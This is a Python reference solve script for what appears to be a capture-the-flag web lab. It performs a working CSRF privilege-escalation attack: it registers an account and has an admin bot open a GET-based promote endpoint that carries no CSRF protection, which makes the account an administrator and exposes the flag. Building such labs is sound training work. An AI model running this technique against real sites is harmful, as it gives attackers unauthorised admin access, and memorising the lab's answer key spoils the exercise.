#!/usr/bin/env python3
"""Reference exploit for lab 15 (Profile).

Usage: python solve.py http://127.0.0.1:<port>

GET /promote/?user=<name> promotes an account to administrator and changes state on a GET
with no CSRF protection. We register our own account and use the "share a link with the
administrator" feature to make the admin bot open /promote/?user=<our account>. The bot
carries its SameSite=Lax admin cookie on the top-level navigation, so our account becomes an
administrator; we then read the flag from the staff dashboard.

Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import time
import urllib.parse
import urllib.request


def token(opener, url):
    page = opener.open(url, timeout=10).read().decode()
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)


def post(opener, url, data):
    body = urllib.parse.urlencode(data).encode()
    return opener.open(url, data=body, timeout=10)


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )
    username = "player_" + str(int(time.time() * 1000) % 1_000_000)
    password = "pw-" + username

    # Register our own (non-admin) account; registration logs us in.
    post(opener, f"{base}/register/", {
        "csrfmiddlewaretoken": token(opener, f"{base}/register/"),
        "username": username,
        "password": password,
    })

    # Ask the admin bot to open a link that promotes our account.
    post(opener, f"{base}/share/", {
        "csrfmiddlewaretoken": token(opener, f"{base}/share/"),
        "url": f"/promote/?user={username}",
    })

    # Wait for the bot to finish its visit.
    deadline = time.monotonic() + 90
    while time.monotonic() < deadline:
        status = json.loads(opener.open(f"{base}/api/bot-status", timeout=10).read())
        visits = status.get("visits") or []
        if visits and visits[0]["state"] in ("done", "failed"):
            break
        time.sleep(1)

    # Our account is now an administrator; read the flag from the staff dashboard.
    dashboard = opener.open(f"{base}/dashboard/", timeout=10).read().decode()
    match = re.search(r"FLAG\{[0-9a-f]+\}", dashboard)
    if not match:
        sys.exit("no flag on the dashboard (promotion did not take effect)")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
